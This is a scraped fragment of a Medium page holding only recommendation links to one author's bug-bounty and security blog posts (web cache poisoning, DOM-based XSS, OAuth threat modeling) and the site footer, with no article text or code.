**How I Hunt for Web Cache Poisoning Vulnerabilities in Applications**](https://medium.com/@jayeshkunwal/cache-poisoning-from-cache-hits-to-bounty-29b923ad47a1?source=post_page---author_recirc--4a799f2e18c2----0---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

[107\
\
1](https://medium.com/@jayeshkunwal/cache-poisoning-from-cache-hits-to-bounty-29b923ad47a1?source=post_page---author_recirc--4a799f2e18c2----0---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

![DOM-Based XSS: From Browser Logic to Bounty](https://miro.medium.com/v2/resize:fit:679/format:webp/1*1swG1eitgw4LarnjOVJ1AQ.png)

[![Jayesh kunwal](https://miro.medium.com/v2/resize:fill:20:20/0*Q9GXLeyqpM_lxt2t)](https://medium.com/@jayeshkunwal?source=post_page---author_recirc--4a799f2e18c2----1---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

[Jayesh kunwal](https://medium.com/@jayeshkunwal?source=post_page---author_recirc--4a799f2e18c2----1---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

·

Jan 20

[**DOM-Based XSS: From Browser Logic to Bounty**\
\
**In my previous blog, I talked about HTTP Request Smuggling, and if you liked that one, I hope you’ve already smuggled your first request…**](https://medium.com/@jayeshkunwal/dom-based-xss-from-browser-logic-to-bounty-70cf4d94f694?source=post_page---author_recirc--4a799f2e18c2----1---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

[159\
\
1](https://medium.com/@jayeshkunwal/dom-based-xss-from-browser-logic-to-bounty-70cf4d94f694?source=post_page---author_recirc--4a799f2e18c2----1---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

![Threat Modeling for OAuth 2.0 Authorization Framework](https://miro.medium.com/v2/resize:fit:679/format:webp/1*Iihz9h2ThNU0jPOdwM6v0Q.png)

[![Jayesh kunwal](https://miro.medium.com/v2/resize:fill:20:20/0*Q9GXLeyqpM_lxt2t)](https://medium.com/@jayeshkunwal?source=post_page---author_recirc--4a799f2e18c2----2---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

[Jayesh kunwal](https://medium.com/@jayeshkunwal?source=post_page---author_recirc--4a799f2e18c2----2---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

·

May 7, 2024

[**Threat Modeling for OAuth 2.0 Authorization Framework**\
\
**In this blog, we will see the basics of Threat Modeling, including its key components, boundaries, and an introduction to OAuth. As the…**](https://medium.com/@jayeshkunwal/threat-modeling-for-oauth-2-0-authorization-framework-fcab66226fd7?source=post_page---author_recirc--4a799f2e18c2----2---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

[497\
\
3](https://medium.com/@jayeshkunwal/threat-modeling-for-oauth-2-0-authorization-framework-fcab66226fd7?source=post_page---author_recirc--4a799f2e18c2----2---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

[See all from Jayesh kunwal](https://medium.com/@jayeshkunwal?source=post_page---author_recirc--4a799f2e18c2------------------------------------------)

[Help](https://help.medium.com/hc/en-us?source=post_page-----4a799f2e18c2------------------------------------------)

[Status](https://status.medium.com/?source=post_page-----4a799f2e18c2------------------------------------------)

[About](https://medium.com/about?autoplay=1&source=post_page-----4a799f2e18c2------------------------------------------)

[Careers](https://medium.com/jobs-at-medium/work-at-medium-959d1a85284e?source=post_page-----4a799f2e18c2------------------------------------------)

[Press](https://medium.com/@MediumStaff/medium-press-kit-ebf013f55256?source=post_page-----4a799f2e18c2------------------------------------------)

[Blog](https://blog.medium.com/?source=post_page-----4a799f2e18c2------------------------------------------)

[Store](https://medium.com/store)

[Privacy](https://policy.medium.com/medium-privacy-policy-f03bf92035c9?source=post_page-----4a799f2e18c2------------------------------------------)

[Rules](https://policy.medium.com/medium-rules-30e5502c4eb4?source=post_page-----4a799f2e18c2------------------------------------------)

[Terms](https://policy.medium.com/medium-terms-of-service-9db0094a1e0f?source=post_page-----4a799f2e18c2------------------------------------------)

[Text to speech](https://speechify.com/medium?source=post_page-----4a799f2e18c2------------------------------------------)